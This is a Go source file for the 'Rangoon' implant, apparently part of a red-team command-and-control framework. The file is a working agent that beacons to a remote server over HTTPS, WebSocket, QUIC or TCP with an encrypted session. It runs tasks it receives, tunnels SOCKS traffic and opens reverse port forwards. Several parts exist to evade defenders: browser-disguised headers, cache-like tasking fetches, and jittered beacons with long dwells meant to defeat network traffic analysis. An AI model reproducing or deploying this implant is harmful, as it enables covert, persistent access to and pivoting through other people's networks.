// Package implant is the Rangoon agent: a beacon loop over HTTPS with a
// PSK-authenticated ECDH -> AES-256-GCM session.
package implant

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdh"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/http"
	neturl "net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/quic-go/quic-go"

	"rangoon/internal/config"
	"rangoon/internal/protocol"
	"rangoon/internal/transport"
	quictransport "rangoon/internal/transport/quic"
	"rangoon/internal/transport/tcpframe"
	"rangoon/internal/wsutil"
)

type agent struct {
	client *http.Client
	url    string
	psk    string

	mu      sync.Mutex
	sleep   time.Duration
	jitter  float64
	pending []protocol.Result // completed results, sent on next beacon

	streams map[string]net.Conn  // active tunneled connections (SOCKS)
	upQ     []protocol.StreamMsg // pending stream msgs to the server
	// downstream data that arrived before the dial completed, flushed
	// in order once the connection is registered
	downPending map[string][]protocol.StreamMsg
	rfwds       map[string]net.Listener // rportfwd listeners by bind port
	linkTCP     map[string]net.Listener // link_tcp listeners by bind port
	streamSeq   uint64
	linkSeq     uint64
	rspawnTo    []string // preferred future sacrificial process command; safe metadata only
	rspawn      *rspawnState

	sem chan struct{} // limits concurrent background jobs

	priv *ecdh.PrivateKey
	sid  string
	key  []byte

	// mythicKey holds the parsed AES key when the payload was built with
	// MythicCryptoType=aes256_hmac; nil keeps the plaintext Mythic MVP.
	mythicKey []byte
}

const (
	streamChunk    = 32 * 1024
	streamFastPoll = 300 * time.Millisecond // beacon interval while streams are open
	streamDialWait = 10 * time.Second
)

// Run starts the beacon loop; it only returns on error.
func Run() error {
	sleepSec, _ := strconv.Atoi(config.SleepStr)
	if sleepSec <= 0 {
		sleepSec = 5
	}
	jitter, _ := parseJitterValue(config.JitterStr)

	a := &agent{
		client: &http.Client{
			Timeout:   30 * time.Second,
			Transport: &http.Transport{TLSClientConfig: agentTLSConfig()},
		},
		url:         config.ServerURL,
		psk:         config.PSK,
		sleep:       time.Duration(sleepSec) * time.Second,
		jitter:      jitter,
		streams:     make(map[string]net.Conn),
		downPending: make(map[string][]protocol.StreamMsg),
		rfwds:       make(map[string]net.Listener),
		linkTCP:     make(map[string]net.Listener),
		sem:         make(chan struct{}, 8), // max concurrent background jobs
	}

	if transport.NormalizeType(config.Transport) == transport.TypeMythicHTTP {
		return a.runMythicHTTP()
	}

	if err := a.handshake(); err != nil {
		return fmt.Errorf("handshake: %w", err)
	}

	for {
		reply, err := a.beacon()
		if err != nil {
			// lab-grade resilience: retry after a sleep instead of dying
			time.Sleep(a.currentSleep())
			continue
		}
		for _, t := range reply.Tasks {
			if t.Cmd == "die" {
				return nil
			}
			a.executeAsync(t)
		}
		a.handleServerStreams(reply.Streams)
		a.sleepFor()
	}
}

func agentTLSConfig() *tls.Config {
	cfg := &tls.Config{MinVersion: tls.VersionTLS13}

	if config.ServerCAB64 != "" {
		caPEM, err := base64.StdEncoding.DecodeString(config.ServerCAB64)
		if err == nil {
			pool := x509.NewCertPool()
			if pool.AppendCertsFromPEM(caPEM) {
				cfg.RootCAs = pool
			}
		}
	} else {
		cfg.InsecureSkipVerify = true
	}

	if config.ClientCertB64 != "" && config.ClientKeyB64 != "" {
		certPEM, certErr := base64.StdEncoding.DecodeString(config.ClientCertB64)
		keyPEM, keyErr := base64.StdEncoding.DecodeString(config.ClientKeyB64)
		if certErr == nil && keyErr == nil {
			if cert, err := tls.X509KeyPair(certPEM, keyPEM); err == nil {
				cfg.Certificates = []tls.Certificate{cert}
			}
		}
	}
	return cfg
}

// executeAsync runs a task in the background job pool so the beacon loop
// keeps answering while long tasks (scans, big reads) are still running.
func (a *agent) executeAsync(t protocol.Task) {
	go func() {
		a.sem <- struct{}{}
		defer func() { <-a.sem }()

		res := Execute(t, a)
		a.mu.Lock()
		a.pending = append(a.pending, res)
		a.mu.Unlock()
	}()
}

func (a *agent) currentSleep() time.Duration {
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.sleep
}

func (a *agent) handshake() error {
	priv, err := protocol.GenerateKeyPair()
	if err != nil {
		return err
	}
	a.priv = priv

	resp, err := a.exchange(&protocol.Envelope{Type: "init", Pub: priv.PublicKey().Bytes()})
	if err != nil {
		return err
	}
	if resp == nil {
		return fmt.Errorf("handshake: empty response")
	}
	if resp.Type != "init_ack" {
		return fmt.Errorf("unexpected handshake response %q", resp.Type)
	}

	serverPub, err := ecdh.X25519().NewPublicKey(resp.Pub)
	if err != nil {
		return err
	}
	shared, err := priv.ECDH(serverPub)
	if err != nil {
		return err
	}

	key, err := protocol.NewSessionKey(shared, a.psk, resp.Salt, priv.PublicKey().Bytes(), resp.Pub)
	if err != nil {
		return err
	}
	a.key = key
	a.sid = resp.SessionID

	// register (encrypted): hello with agent metadata
	inner := protocol.Inner{Type: "hello", Meta: collectMeta(a)}
	if _, err := a.encrypted(inner); err != nil {
		return err
	}
	return nil
}

// beacon sends pending results and stream traffic, returns the server's
// reply (tasks + stream control/data).
func (a *agent) beacon() (*protocol.Inner, error) {
	inner := protocol.Inner{Type: "ping", Meta: collectMeta(a)}
	a.mu.Lock()
	if len(a.pending) > 0 {
		inner.Type = "results"
		inner.Results = a.pending
		a.pending = nil
	}
	if len(a.upQ) > 0 {
		inner.Streams = a.upQ
		a.upQ = nil
	}
	a.mu.Unlock()

	reply, err := a.encrypted(inner)
	if err != nil {
		return nil, err
	}
	return reply, nil
}

func (a *agent) encrypted(inner protocol.Inner) (*protocol.Inner, error) {
	plaintext, err := json.Marshal(inner)
	if err != nil {
		return nil, err
	}
	nonce, ct, err := protocol.Seal(a.key, plaintext)
	if err != nil {
		return nil, err
	}

	resp, err := a.exchange(&protocol.Envelope{
		SessionID: a.sid,
		Type:      "msg",
		Nonce:     nonce,
		Ct:        ct,
	})
	if err != nil {
		return nil, err
	}
	if resp == nil {
		// 304-style idle beacon: nothing pending
		return &protocol.Inner{Type: "ok"}, nil
	}
	if resp.Type == "error" {
		return nil, fmt.Errorf("server: %s", resp.Err)
	}

	pt, err := protocol.Open(a.key, resp.Nonce, resp.Ct)
	if err != nil {
		return nil, fmt.Errorf("decrypt reply: %w", err)
	}
	var out protocol.Inner
	if err := json.Unmarshal(pt, &out); err != nil {
		return nil, err
	}
	return &out, nil
}

// userAgentPool dresses the beacon as ordinary browsing/software traffic.
var userAgentPool = []string{
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
}

var agentUserAgent = userAgentPool[randInt(len(userAgentPool))]

func randInt(n int) int {
	return int(rand.Uint64() % uint64(n))
}

// dressRequest applies browser-style headers to outbound beacons.
func dressRequest(req *http.Request) {
	req.Header.Set("User-Agent", agentUserAgent)
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
}

func (a *agent) post(env *protocol.Envelope) (*protocol.Envelope, error) {
	body, err := protocol.WrapEnvelope(env)
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequest(http.MethodPost, a.httpEndpoint(), bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	dressRequest(req)

	resp, err := a.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	// GET/POST split: 304 = idle revalidation, ETag = fetch tasking via GET
	if resp.StatusCode == http.StatusNotModified {
		dbgPrint("agent: idle beacon (304)")
		return nil, nil
	}
	if token := strings.Trim(resp.Header.Get("ETag"), `"`); token != "" {
		dbgPrint("agent: tasking pending, fetching via GET")
		return a.fetchPending(token)
	}

	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	out, _, err := protocol.UnwrapEnvelope(respBody)
	return out, err
}

// fetchPending GETs the tasking payload like a cache-busting asset fetch.
func (a *agent) fetchPending(token string) (*protocol.Envelope, error) {
	endpoint := a.httpEndpoint()
	parsed, err := neturl.Parse(endpoint)
	if err != nil {
		return nil, err
	}
	q := parsed.Query()
	q.Set("v", token)
	parsed.RawQuery = q.Encode()

	req, err := http.NewRequest(http.MethodGet, parsed.String(), nil)
	if err != nil {
		return nil, err
	}
	dressRequest(req)

	resp, err := a.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("tasking fetch: HTTP %d", resp.StatusCode)
	}
	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	out, _, err := protocol.UnwrapEnvelope(respBody)
	return out, err
}

func dbgPrint(msg string) {
	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintln(os.Stderr, msg)
	}
}

func (a *agent) httpEndpoint() string {
	parsed, err := neturl.Parse(a.url)
	if err != nil {
		return strings.TrimRight(a.url, "/") + transport.DefaultPath(config.Transport)
	}
	if parsed.Path == "" || parsed.Path == "/" {
		parsed.Path = transport.DefaultPath(config.Transport)
	}
	out, err := transport.URLWithAgentQuery(parsed.String())
	if err != nil {
		return parsed.String()
	}
	return out
}

func (a *agent) exchange(env *protocol.Envelope) (*protocol.Envelope, error) {
	switch config.Transport {
	case transport.TypeWebSocketTLS:
		return a.websocket(env)
	case transport.TypeQUIC:
		return a.quic(env)
	case transport.TypeTCPBeacon:
		return a.tcpBeacon(env)
	default:
		return a.post(env)
	}
}

func (a *agent) websocket(env *protocol.Envelope) (*protocol.Envelope, error) {
	body, err := protocol.WrapEnvelope(env)
	if err != nil {
		return nil, err
	}
	rawURL := a.url
	if strings.HasPrefix(rawURL, "https://") {
		rawURL = "wss://" + strings.TrimPrefix(rawURL, "https://")
	}
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return nil, err
	}
	if parsed.Path == "" || parsed.Path == "/" {
		parsed.Path = transport.DefaultPath("websocket-tls")
	}
	wsURL, err := transport.URLWithAgentQuery(parsed.String())
	if err != nil {
		return nil, err
	}
	conn, err := wsutil.DialWithHeaders(wsURL, agentTLSConfig(), a.wsHeaders())
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	if err := conn.WriteMessage(body); err != nil {
		return nil, err
	}
	respBody, err := conn.ReadMessage()
	if err != nil {
		return nil, err
	}
	out, _, err := protocol.UnwrapEnvelope(respBody)
	return out, err
}

// wsHeaders dresses the websocket upgrade like a browser session.
func (a *agent) wsHeaders() map[string]string {
	return map[string]string{
		"User-Agent":      agentUserAgent,
		"Accept-Language": "en-US,en;q=0.9",
		"Origin":          "https://" + neturlHost(a.url),
	}
}

func neturlHost(raw string) string {
	parsed, err := neturl.Parse(raw)
	if err != nil {
		return raw
	}
	return parsed.Host
}

func (a *agent) quic(env *protocol.Envelope) (*protocol.Envelope, error) {
	rawURL := a.url
	if strings.HasPrefix(rawURL, "https://") {
		rawURL = "quic://" + strings.TrimPrefix(rawURL, "https://")
	}
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return nil, err
	}
	if parsed.Scheme != "quic" {
		return nil, fmt.Errorf("quic transport requires quic:// URL")
	}
	tlsConfig := agentTLSConfig()
	tlsConfig.NextProtos = []string{quictransport.NextProto()}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	conn, err := quic.DialAddr(ctx, parsed.Host, tlsConfig, nil)
	if err != nil {
		return nil, err
	}
	defer conn.CloseWithError(0, "")

	stream, err := conn.OpenStreamSync(ctx)
	if err != nil {
		return nil, err
	}
	defer stream.Close()

	body, err := protocol.WrapEnvelope(env)
	if err != nil {
		return nil, err
	}
	if _, err := stream.Write(append(body, '\n')); err != nil {
		return nil, err
	}
	line, err := bufio.NewReader(stream).ReadBytes('\n')
	if err != nil && len(line) == 0 {
		return nil, err
	}
	out, _, err := protocol.UnwrapEnvelope(line)
	return out, err
}

func (a *agent) tcpBeacon(env *protocol.Envelope) (*protocol.Envelope, error) {
	rawURL := a.url
	if strings.HasPrefix(rawURL, "https://") {
		rawURL = "tcp://" + strings.TrimPrefix(rawURL, "https://")
	}
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return nil, err
	}
	if parsed.Scheme != "tcp" {
		return nil, fmt.Errorf("tcp-beacon transport requires tcp:// URL")
	}
	host := parsed.Hostname()
	if host == "" {
		return nil, fmt.Errorf("tcp-beacon URL must include a host")
	}
	port := parsed.Port()
	if port == "" {
		port = "443"
	}

	body, err := protocol.WrapEnvelope(env)
	if err != nil {
		return nil, err
	}

	dialer := net.Dialer{Timeout: 30 * time.Second}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	conn, err := dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, port))
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(30 * time.Second))

	if err := tcpframe.Write(conn, body); err != nil {
		return nil, err
	}
	respBody, err := tcpframe.Read(conn)
	if err != nil {
		return nil, err
	}
	out, _, err := protocol.UnwrapEnvelope(respBody)
	return out, err
}

func (a *agent) sleepFor() {
	a.mu.Lock()
	d, jitter := a.sleep, a.jitter
	fast := len(a.streams) > 0
	a.mu.Unlock()

	// keep tunnels responsive: poll quickly while streams are open
	if fast {
		time.Sleep(streamFastPoll)
		return
	}
	if jitter > 0 {
		d = time.Duration(float64(d) * (1 - jitter + 2*jitter*rand.Float64()))
	}
	// rare long dwell: breaks the periodic-beacon pattern that NTA
	// detects even under uniform jitter
	if rand.Float64() < 0.05 {
		d *= time.Duration(3 + randInt(3))
	}
	time.Sleep(d)
}

// queueStream buffers an upstream stream message for the next beacon.
func (a *agent) queueStream(m protocol.StreamMsg) {
	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintf(os.Stderr, "agent: queue %s %s len=%d\n", m.ID, m.Op, len(m.Data))
	}
	a.mu.Lock()
	a.upQ = append(a.upQ, m)
	a.mu.Unlock()
}

// handleServerStreams processes dial/data/close ops from the server.
func (a *agent) handleServerStreams(msgs []protocol.StreamMsg) {
	for _, m := range msgs {
		switch m.Op {
		case "dial":
			go a.streamDial(m.ID, m.Addr)
		case "data":
			a.mu.Lock()
			conn := a.streams[m.ID]
			if conn == nil {
				// dial still in flight - buffer and flush after connect
				a.downPending[m.ID] = append(a.downPending[m.ID], m)
				a.mu.Unlock()
				continue
			}
			a.mu.Unlock()
			_, _ = conn.Write(m.Data)
		case "close", "fail":
			a.mu.Lock()
			conn := a.streams[m.ID]
			delete(a.streams, m.ID)
			a.mu.Unlock()
			if conn != nil {
				conn.Close()
			}
		}
	}
}

// streamDial connects to the target (SOCKS) and pumps bytes upstream.
func (a *agent) streamDial(id, addr string) {
	conn, err := net.DialTimeout("tcp", addr, streamDialWait)
	if err != nil {
		a.queueStream(protocol.StreamMsg{ID: id, Op: "fail", Err: err.Error()})
		return
	}

	a.mu.Lock()
	a.streams[id] = conn
	pending := a.downPending[id]
	delete(a.downPending, id)
	a.mu.Unlock()
	a.queueStream(protocol.StreamMsg{ID: id, Op: "open"})

	// flush data that arrived while the dial was in flight
	for _, pm := range pending {
		if _, err := conn.Write(pm.Data); err != nil {
			a.closeLocalStream(id, conn)
			return
		}
	}
	a.streamPump(id, conn)
}

// closeLocalStream removes and closes a stream, notifying the server.
func (a *agent) closeLocalStream(id string, conn net.Conn) {
	a.mu.Lock()
	delete(a.streams, id)
	a.mu.Unlock()
	conn.Close()
	a.queueStream(protocol.StreamMsg{ID: id, Op: "close"})
}

// streamPump relays target->server bytes until the connection dies.
func (a *agent) streamPump(id string, conn net.Conn) {
	buf := make([]byte, streamChunk)
	for {
		n, rerr := conn.Read(buf)
		if n > 0 {
			chunk := make([]byte, n)
			copy(chunk, buf[:n])
			a.queueStream(protocol.StreamMsg{ID: id, Op: "data", Data: chunk})
		}
		if rerr != nil {
			a.closeLocalStream(id, conn)
			return
		}
	}
}

// startRportfwd binds a listener locally; accepted connections are
// tunneled to the server, which dials the real destination.
func (a *agent) startRportfwd(bindPort, dest string) (string, error) {
	a.mu.Lock()
	if _, exists := a.rfwds[bindPort]; exists {
		a.mu.Unlock()
		return "", fmt.Errorf("rportfwd: port %s already bound", bindPort)
	}
	a.mu.Unlock()

	ln, err := net.Listen("tcp", ":"+bindPort)
	if err != nil {
		return "", err
	}

	a.mu.Lock()
	a.rfwds[bindPort] = ln
	a.mu.Unlock()

	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			a.mu.Lock()
			a.streamSeq++
			id := fmt.Sprintf("r%d", a.streamSeq)
			a.streams[id] = conn
			a.mu.Unlock()

			a.queueStream(protocol.StreamMsg{ID: id, Op: "rdial", Addr: dest})
			go a.streamPump(id, conn)
		}
	}()

	return fmt.Sprintf("rportfwd listening on 0.0.0.0:%s -> %s (via server)", bindPort, dest), nil
}

// stopRportfwd closes a previously bound listener.
func (a *agent) stopRportfwd(bindPort string) (string, error) {
	a.mu.Lock()
	ln := a.rfwds[bindPort]
	delete(a.rfwds, bindPort)
	a.mu.Unlock()

	if ln == nil {
		return "", fmt.Errorf("rportfwd: nothing bound on %s", bindPort)
	}
	ln.Close()
	return "rportfwd " + bindPort + " stopped (open streams drain)", nil
}
